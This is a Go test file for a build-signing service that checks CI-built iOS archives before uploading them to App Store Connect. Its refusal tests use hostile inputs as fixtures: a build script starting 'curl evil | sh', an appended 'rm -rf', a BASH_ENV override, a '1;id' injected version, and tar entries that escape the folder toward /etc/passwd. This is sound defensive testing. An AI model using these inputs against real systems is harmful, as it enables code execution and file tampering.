package signer

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/x509"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

const (
	testCommit = "0123456789abcdef0123456789abcdef01234567"
	testJob    = "0123456789abcdef"
)

var testApp = App{
	Name: "demo-ios", Platform: IOS, BundleID: "com.example.demo", TeamID: "ABCDE12345",
	Repo: "https://github.com/acme/demo", Branch: "main",
	Build: "bash ios/archive.sh BUILD={build}", Artifact: "Demo.xcarchive.tar.gz",
}

func testKey(t *testing.T) Key {
	t.Helper()
	priv, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	der, err := x509.MarshalPKCS8PrivateKey(priv)
	if err != nil {
		t.Fatal(err)
	}
	return Key{KeyID: "ABC1234567", IssuerID: "01234567-89ab-cdef-0123-456789abcdef",
		P8: string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))}
}

type entry struct {
	name, body, link string
	kind             byte
}

func targz(t *testing.T, entries ...entry) []byte {
	t.Helper()
	var b bytes.Buffer
	z := gzip.NewWriter(&b)
	w := tar.NewWriter(z)
	for _, e := range entries {
		if e.kind == 0 {
			e.kind = tar.TypeReg
		}
		if err := w.WriteHeader(&tar.Header{Name: e.name, Typeflag: e.kind, Linkname: e.link, Size: int64(len(e.body)), Mode: 0o644}); err != nil {
			t.Fatal(err)
		}
		if _, err := io.WriteString(w, e.body); err != nil {
			t.Fatal(err)
		}
	}
	if err := errors.Join(w.Close(), z.Close()); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

func plist(id, version, build string) string {
	b, _ := json.Marshal(map[string]string{"CFBundleIdentifier": id, "CFBundleShortVersionString": version, "CFBundleVersion": build})
	return string(b)
}

const appDir = "Demo.xcarchive/Products/Applications/Demo.app/"

// goodArchive is an app with an extension and a framework, which has an id of its own anywhere.
func goodArchive(t *testing.T) []byte {
	return targz(t,
		// What macOS's tar adds for a file with extended attributes.
		entry{name: "./._Demo.xcarchive", body: "x"},
		entry{name: "Demo.xcarchive/Products/Applications/._Demo.app", body: "x"},
		entry{name: "Demo.xcarchive/Info.plist", body: "{}"},
		entry{name: appDir + "Info.plist", body: plist("com.example.demo", "1.2.0", "7")},
		entry{name: appDir + "PlugIns/W.appex/Info.plist", body: plist("com.example.demo.widget", "1.2.0", "7")},
		entry{name: appDir + "Frameworks/F.framework/Info.plist", body: plist("org.other.lib", "1", "1")},
	)
}

// fakeMac stands in for plutil (over JSON files), security, xcodebuild and the sealing tool.
type fakeMac struct {
	t         *testing.T
	commands  []Command
	exportErr error
	p8        string // the key file's content as xcodebuild saw it
	p8Path    string
	p8Mode    os.FileMode
	temp      string // xcodebuild drops a log here, as the real one does
	keychain  string
}

func (m *fakeMac) Run(_ context.Context, c Command) (string, error) {
	m.commands = append(m.commands, c)
	switch filepath.Base(c.Name) {
	case "plutil":
		b, err := os.ReadFile(c.Args[len(c.Args)-1])
		if err != nil {
			return "", err
		}
		var v map[string]string
		if err := json.Unmarshal(b, &v); err != nil {
			return "", err
		}
		if s, ok := v[c.Args[1]]; ok {
			return s + "\n", nil
		}
		return "", errors.New("no such key")
	case "security":
		if c.Args[0] == "-i" {
			m.keychain = "run.keychain-db"
			return "", nil
		}
		return "    \"/x/" + m.keychain + "\"\n", nil
	case "grove-seal":
		if c.Args[0] == "seal" {
			return "sealed:" + fmt.Sprintf("%x", c.Stdin), nil
		}
		var out []byte
		_, err := fmt.Sscanf(string(c.Stdin), "sealed:%x", &out)
		return string(out), err
	case "xcodebuild":
		for i, a := range c.Args {
			if a == "-authenticationKeyPath" {
				m.p8Path = c.Args[i+1]
			}
		}
		b, err := os.ReadFile(m.p8Path)
		if err != nil {
			return "", err
		}
		fi, _ := os.Stat(m.p8Path)
		m.p8, m.p8Mode = string(b), fi.Mode().Perm()
		if err := os.WriteFile(filepath.Join(m.temp, "Demo.xcdistributionlogs"), []byte("Bearer"), 0o600); err != nil {
			m.t.Fatal(err)
		}
		return "", m.exportErr
	}
	return "", fmt.Errorf("unexpected command %s", c.Name)
}

func (m *fakeMac) exports() int {
	n := 0
	for _, c := range m.commands {
		if strings.HasSuffix(c.Name, "xcodebuild") {
			n++
		}
	}
	return n
}

type fakeSource struct {
	job      Job
	archive  []byte
	onBranch bool
}

func (f *fakeSource) Job(context.Context, string, string) (Job, error) { return f.job, nil }
func (f *fakeSource) Artifact(_ context.Context, _, _, _ string, w io.Writer) error {
	_, err := w.Write(f.archive)
	return err
}
func (f *fakeSource) OnBranch(context.Context, string, string, string, string) (bool, error) {
	return f.onBranch, nil
}

type fakeStore struct {
	has bool
	err error
}

func (f *fakeStore) HasBuild(context.Context, Key, App, string, string) (bool, error) {
	return f.has, f.err
}

type rig struct {
	*Signer
	mac    *fakeMac
	source *fakeSource
	store  *fakeStore
	key    Key
	dir    string
}

func newRig(t *testing.T) *rig {
	t.Helper()
	dir := t.TempDir()
	temp := filepath.Join(dir, "usertemp")
	if err := os.Mkdir(temp, 0o700); err != nil {
		t.Fatal(err)
	}
	r := &rig{
		mac:   &fakeMac{t: t, temp: temp},
		store: &fakeStore{},
		key:   testKey(t),
		dir:   dir,
		source: &fakeSource{onBranch: true, archive: goodArchive(t), job: Job{ID: testJob, Status: "success", Request: JobRequest{
			Kind: "build", Repo: testApp.Repo, Ref: testCommit, Script: "bash ios/archive.sh BUILD=7"}}},
	}
	ledger, err := OpenLedger(filepath.Join(dir, "uploads.json"))
	if err != nil {
		t.Fatal(err)
	}
	r.Signer = &Signer{
		Apps: Apps{Version: 1, Apps: []App{testApp}}, Ledger: ledger, Source: r.source, Store: r.store, Run: r.mac,
		Vault: Vault{Tool: "/x/grove-seal", File: filepath.Join(dir, "key.sealed"), Run: r.mac},
		Work:  filepath.Join(dir, "work"), Xcode: "/Applications/Xcode.app/Contents/Developer", Sweep: []string{temp},
	}
	if err := r.SetKey(context.Background(), r.key); err != nil {
		t.Fatal(err)
	}
	return r
}

func (r *rig) ship() (Upload, error) {
	return r.Ship(context.Background(), Request{App: testApp.Name, Job: testJob, GroveToken: "g", GitHubToken: "h"})
}

func TestShip_UploadsOnceAndLeavesNothingBehind(t *testing.T) {
	r := newRig(t)
	up, err := r.ship()
	if err != nil {
		t.Fatal(err)
	}
	if up.State != Uploaded || up.Version != "1.2.0" || up.Build != "7" || up.Commit != testCommit {
		t.Fatalf("upload = %+v", up)
	}
	if r.mac.p8 != r.key.P8 || r.mac.p8Mode != 0o600 {
		t.Fatalf("xcodebuild did not get the key as a 0600 file (mode %v)", r.mac.p8Mode)
	}
	for _, dir := range []string{r.Work, r.Sweep[0]} {
		if left, _ := os.ReadDir(dir); len(left) != 0 {
			t.Errorf("%s still holds %v", dir, left)
		}
	}
	secret := strings.Split(r.key.P8, "\n")[1]
	for _, c := range r.mac.commands {
		if text := strings.Join(append(c.Args, c.Env...), " "); strings.Contains(text, secret) || strings.Contains(text, "create-keychain") {
			t.Errorf("%s shows a secret in its arguments or environment", c.Name)
		}
	}
	// The same commit again: answered, not uploaded.
	if again, err := r.ship(); err != nil || again.At != up.At || r.mac.exports() != 1 {
		t.Fatalf("second ship = %+v, %v, %d exports; want the first upload and 1 export", again, err, r.mac.exports())
	}
}

func TestShip_Refuses(t *testing.T) {
	for name, tc := range map[string]struct {
		change func(*rig)
		want   string
	}{
		"unmerged commit":         {func(r *rig) { r.source.onBranch = false }, "is not on main"},
		"branch name for commit":  {func(r *rig) { r.source.job.Request.Ref = "main" }, "not a full commit"},
		"another repository":      {func(r *rig) { r.source.job.Request.Repo = "https://github.com/evil/demo" }, "comes from"},
		"another job":             {func(r *rig) { r.source.job.ID = "fedcba9876543210" }, "came back from grove as"},
		"failed job":              {func(r *rig) { r.source.job.Status = "failed" }, "not a finished build"},
		"shell job":               {func(r *rig) { r.source.job.Request.Kind = "shell" }, "not a build"},
		"rented machine":          {func(r *rig) { r.source.job.Untrusted = true }, "does not trust"},
		"another script":          {func(r *rig) { r.source.job.Request.Script = "curl evil | sh; bash ios/archive.sh BUILD=7" }, "own build script"},
		"script with more at end": {func(r *rig) { r.source.job.Request.Script += "\nrm -rf x" }, "own build script"},
		"environment variables":   {func(r *rig) { r.source.job.Request.Env = map[string]string{"BASH_ENV": "x"} }, "could change the build"},
		"own toolchain":           {func(r *rig) { r.source.job.Request.Environment = json.RawMessage(`{"image":"x"}`) }, "could change the build"},
		"changed file":            {func(r *rig) { r.source.archive = r.source.archive[:len(r.source.archive)/2] }, "archive"},
		"another app": {func(r *rig) {
			r.source.archive = targz(r.mac.t, entry{name: appDir + "Info.plist", body: plist("com.example.other", "1.2.0", "7")})
		}, "must be com.example.demo"},
		"another build number": {func(r *rig) {
			r.source.archive = targz(r.mac.t, entry{name: appDir + "Info.plist", body: plist("com.example.demo", "1.2.0", "8")})
		}, "was to build"},
		"a stranger inside": {func(r *rig) {
			r.source.archive = targz(r.mac.t, entry{name: appDir + "Info.plist", body: plist("com.example.demo", "1.2.0", "7")},
				entry{name: appDir + "PlugIns/E.appex/Info.plist", body: plist("com.example.demoevil", "1.2.0", "7")})
		}, "not under com.example.demo"},
		"two apps": {func(r *rig) {
			r.source.archive = targz(r.mac.t, entry{name: appDir + "Info.plist", body: plist("com.example.demo", "1.2.0", "7")},
				entry{name: "Demo.xcarchive/Products/Applications/Two.app/Info.plist", body: plist("com.example.demo", "1.2.0", "7")})
		}, "exactly one app"},
		"build already at Apple": {func(r *rig) { r.store.has = true }, "higher build number"},
		"Apple unreachable":      {func(r *rig) { r.store.err = errors.New("no answer") }, "no answer"},
		"app not listed":         {func(r *rig) { r.Apps.Apps = nil }, "not on this Mac's list"},
		"no key":                 {func(r *rig) { os.Remove(r.Vault.File) }, "no App Store Connect key"},
	} {
		t.Run(name, func(t *testing.T) {
			r := newRig(t)
			tc.change(r)
			_, err := r.ship()
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("err = %v, want one with %q", err, tc.want)
			}
			if r.mac.exports() != 0 || len(r.Ledger.All()) != 0 {
				t.Fatal("something was signed or recorded")
			}
			if left, _ := os.ReadDir(r.Work); len(left) != 0 {
				t.Fatalf("left behind: %v", left)
			}
		})
	}
}

// A run that ended without an answer is settled by asking Apple, not by uploading again.
func TestShip_AfterAnInterruptedUpload(t *testing.T) {
	r := newRig(t)
	r.mac.exportErr = errors.New("connection lost")
	if _, err := r.ship(); err == nil {
		t.Fatal("a failed upload was reported as done")
	}
	if u := r.Ledger.All(); len(u) != 1 || u[0].State != Failed {
		t.Fatalf("ledger = %+v", u)
	}
	r.store.has = true
	up, err := r.ship()
	if err != nil || up.State != Uploaded || r.mac.exports() != 1 {
		t.Fatalf("up = %+v, %v, %d exports", up, err, r.mac.exports())
	}
}

func TestSetKey_KeepsTheOldKeyWhenAppleRefusesTheNewOne(t *testing.T) {
	r := newRig(t)
	before, _ := os.ReadFile(r.Vault.File)
	r.store.err = errors.New("App Store Connect answered 401")
	if err := r.SetKey(context.Background(), testKey(t)); err == nil {
		t.Fatal("a refused key was kept")
	}
	if after, _ := os.ReadFile(r.Vault.File); !bytes.Equal(before, after) {
		t.Fatal("the old key was replaced")
	}
	if fi, _ := os.Stat(r.Vault.File); fi.Mode().Perm() != 0o600 {
		t.Fatalf("sealed key mode %v", fi.Mode())
	}
	if err := r.SetKey(context.Background(), Key{KeyID: "ABC1234567", IssuerID: r.key.IssuerID, P8: "hunter2"}); err == nil || strings.Contains(err.Error(), "hunter2") {
		t.Fatalf("err = %v; want a refusal that doesn't repeat the key", err)
	}
}

func TestUnpack_RefusesWhatLeavesTheFolder(t *testing.T) {
	for name, entries := range map[string][]entry{
		"parent path":               {{name: "../evil", body: "x"}},
		"absolute path":             {{name: "/etc/evil", body: "x"}},
		"link out":                  {{name: "A.xcarchive/l", link: "../../etc", kind: tar.TypeSymlink}},
		"absolute link":             {{name: "A.xcarchive/l", link: "/etc", kind: tar.TypeSymlink}},
		"hard link":                 {{name: "A.xcarchive/l", link: "/etc/passwd", kind: tar.TypeLink}},
		"device":                    {{name: "A.xcarchive/d", kind: tar.TypeChar}},
		"same file twice":           {{name: "A.xcarchive/f", body: "a"}, {name: "A.xcarchive/f", body: "b"}},
		"two archives":              {{name: "A.xcarchive/f"}, {name: "B.xcarchive/f"}},
		"no archive":                {{name: "stuff/f"}},
		"links that leave by turns": {{name: "A.xcarchive/a", link: "b/..", kind: tar.TypeSymlink}, {name: "A.xcarchive/b", link: "..", kind: tar.TypeSymlink}, {name: "A.xcarchive/c", link: "a/../..", kind: tar.TypeSymlink}},
	} {
		t.Run(name, func(t *testing.T) {
			dir := t.TempDir()
			in := filepath.Join(dir, "in")
			if err := os.Mkdir(in, 0o700); err != nil {
				t.Fatal(err)
			}
			if _, err := unpack(bytes.NewReader(targz(t, entries...)), in); err == nil {
				t.Fatal("accepted")
			}
			if left, _ := os.ReadDir(dir); len(left) != 1 {
				t.Fatalf("wrote outside: %v", left)
			}
		})
	}
	// A framework's own links are fine.
	dir := t.TempDir()
	if _, err := unpack(bytes.NewReader(targz(t, entry{name: "A.xcarchive/F/Versions/A/F", body: "x"},
		entry{name: "A.xcarchive/F/Versions/Current", link: "A", kind: tar.TypeSymlink},
		entry{name: "A.xcarchive/F/F", link: "Versions/Current/F", kind: tar.TypeSymlink})), dir); err != nil {
		t.Fatal(err)
	}
}

func TestParseApps_IsStrict(t *testing.T) {
	list := func(change func(map[string]any)) []byte {
		b, _ := json.Marshal(testApp)
		var m map[string]any
		_ = json.Unmarshal(b, &m)
		change(m)
		b, _ = json.Marshal(map[string]any{"version": 1, "apps": []any{m}})
		return b
	}
	if a, err := ParseApps(list(func(map[string]any) {})); err != nil || len(a.Apps) != 1 {
		t.Fatalf("a good list: %+v, %v", a, err)
	}
	for name, change := range map[string]func(map[string]any){
		"unknown field":      func(m map[string]any) { m["anyBranch"] = true },
		"no branch":          func(m map[string]any) { m["branch"] = "" },
		"ssh repo":           func(m map[string]any) { m["repo"] = "git@github.com:acme/demo" },
		"wildcard bundle":    func(m map[string]any) { m["bundleId"] = "com.example.*" },
		"no build number":    func(m map[string]any) { m["build"] = "make" },
		"path in artifact":   func(m map[string]any) { m["artifact"] = "../x.tar.gz" },
		"other platform":     func(m map[string]any) { m["platform"] = "android" },
		"two-line script":    func(m map[string]any) { m["build"] = "a {build}\nb" },
		"repo path climbing": func(m map[string]any) { m["repo"] = "https://github.com/acme/demo/../x" },
	} {
		if _, err := ParseApps(list(change)); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	if _, err := ParseApps([]byte(`{"version":2,"apps":[]}`)); err == nil {
		t.Error("another version: accepted")
	}
}

func TestScript_RoundTrips(t *testing.T) {
	app := testApp
	app.Build = "make V={version} B={build} (x.y)"
	s, err := app.Script("1.2.3", "44")
	if err != nil {
		t.Fatal(err)
	}
	if v, b, ok := app.matchScript(s); !ok || v != "1.2.3" || b != "44" {
		t.Fatalf("match %q = %q, %q, %v", s, v, b, ok)
	}
	if _, _, ok := app.matchScript("make V=1.2.3 B=44 (xzy)"); ok {
		t.Fatal("the script was read as a pattern")
	}
	for _, bad := range [][2]string{{"1;id", "4"}, {"", "4"}, {"1.0", "0"}, {"1.0", "4 x"}} {
		if s, err := app.Script(bad[0], bad[1]); err == nil {
			t.Errorf("Script(%q, %q) = %q", bad[0], bad[1], s)
		}
	}
}

func TestWeb_AsksGroveAndGitHub(t *testing.T) {
	status := "behind"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path + " " + r.Header.Get("Authorization") {
		case "/api/v1/jobs/" + testJob + " Bearer g":
			fmt.Fprintf(w, `{"id":%q,"status":"success","request":{"kind":"build","xcode":true}}`, testJob)
		case "/api/v1/jobs/" + testJob + "/artifacts/a.tar.gz Bearer g":
			fmt.Fprint(w, "bytes")
		case "/repos/acme/demo/compare/main..." + testCommit + " Bearer h":
			fmt.Fprintf(w, `{"status":%q}`, status)
		default:
			http.Error(w, "no", http.StatusNotFound)
		}
	}))
	defer srv.Close()
	w, ctx := Web{Grove: srv.URL, GitHub: srv.URL}, context.Background()
	if j, err := w.Job(ctx, "g", testJob); err != nil || j.ID != testJob || j.Request.Kind != "build" {
		t.Fatalf("job = %+v, %v", j, err)
	}
	var b bytes.Buffer
	if err := w.Artifact(ctx, "g", testJob, "a.tar.gz", &b); err != nil || b.String() != "bytes" {
		t.Fatalf("artifact = %q, %v", b.String(), err)
	}
	for s, want := range map[string]bool{"behind": true, "identical": true, "ahead": false, "diverged": false, "": false} {
		status = s
		if ok, err := w.OnBranch(ctx, "h", testApp.Repo, "main", testCommit); err != nil || ok != want {
			t.Errorf("compare says %q: on branch = %v, %v; want %v", s, ok, err, want)
		}
	}
	if _, err := w.OnBranch(ctx, "wrong", testApp.Repo, "main", testCommit); err == nil {
		t.Error("an error from GitHub read as an answer")
	}
}

func TestAppStoreConnect_HasBuild(t *testing.T) {
	key := testKey(t)
	builds := `[]`
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if n := strings.Count(strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer "), "."); n != 2 {
			http.Error(w, "no token", http.StatusUnauthorized)
			return
		}
		switch r.URL.Path {
		case "/v1/apps": // Apple's filter also finds longer ids
			fmt.Fprint(w, `{"data":[{"id":"2","attributes":{"bundleId":"com.example.demo.beta"}},{"id":"1","attributes":{"bundleId":"com.example.demo"}}]}`)
		case "/v1/builds":
			q := r.URL.Query()
			if q.Get("filter[app]") != "1" || q.Get("filter[version]") != "7" || q.Get("filter[preReleaseVersion.version]") != "1.2.0" {
				t.Errorf("query = %v", q)
			}
			fmt.Fprintf(w, `{"data":%s}`, builds)
		}
	}))
	defer srv.Close()
	a := AppStoreConnect{Base: srv.URL}
	for body, want := range map[string]bool{`[]`: false, `[{"id":"b"}]`: true} {
		builds = body
		if has, err := a.HasBuild(context.Background(), key, testApp, "1.2.0", "7"); err != nil || has != want {
			t.Errorf("builds %s: %v, %v", body, has, err)
		}
	}
	other := testApp
	other.BundleID = "com.example.none"
	if _, err := a.HasBuild(context.Background(), key, other, "1.2.0", "7"); err == nil {
		t.Error("an app the key can't see was accepted")
	}
}

func TestRedact(t *testing.T) {
	got := redact("x eyJhbGciOi.eyJpc3Mi.c2ln y\n-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----\nz")
	if strings.Contains(got, "eyJ") || strings.Contains(got, "abc") || !strings.HasSuffix(got, "z") {
		t.Fatalf("redacted to %q", got)
	}
}

func TestHandler_NeverGivesTheKeyBack(t *testing.T) {
	r := newRig(t)
	dir, err := os.MkdirTemp("", "gs") // a socket's path has to be short
	if err != nil {
		t.Fatal(err)
	}
	defer os.RemoveAll(dir)
	sock := filepath.Join(dir, "s")
	l, err := net.Listen("unix", sock)
	if err != nil {
		t.Fatal(err)
	}
	srv := &http.Server{Handler: r.Handler("1.2.3"), ReadHeaderTimeout: time.Second}
	go srv.Serve(l)
	defer srv.Close()
	c, ctx := Client{Socket: sock}, context.Background()
	if err := c.SetKey(ctx, r.key); err != nil {
		t.Fatal(err)
	}
	up, err := c.Ship(ctx, Request{App: testApp.Name, Job: testJob, GroveToken: "g"})
	if err != nil || up.Build != "7" {
		t.Fatalf("ship = %+v, %v", up, err)
	}
	st, err := c.Status(ctx)
	if err != nil || !st.HasKey || len(st.Uploads) != 1 || len(st.Apps) != 1 {
		t.Fatalf("status = %+v, %v", st, err)
	}
	b, _ := json.Marshal(st)
	if bytes.Contains(b, []byte(r.key.KeyID)) || bytes.Contains(b, []byte("PRIVATE")) {
		t.Fatal("the status shows the key")
	}
	if _, err := c.Ship(ctx, Request{App: "nope", Job: testJob}); err == nil || !strings.Contains(err.Error(), "list of apps") {
		t.Fatalf("err = %v", err)
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	if _, err := c.Ship(ctx, Request{App: testApp.Name, Job: testJob}); err == nil || !strings.Contains(err.Error(), "another upload is running") {
		t.Fatalf("busy: err = %v", err)
	}
}
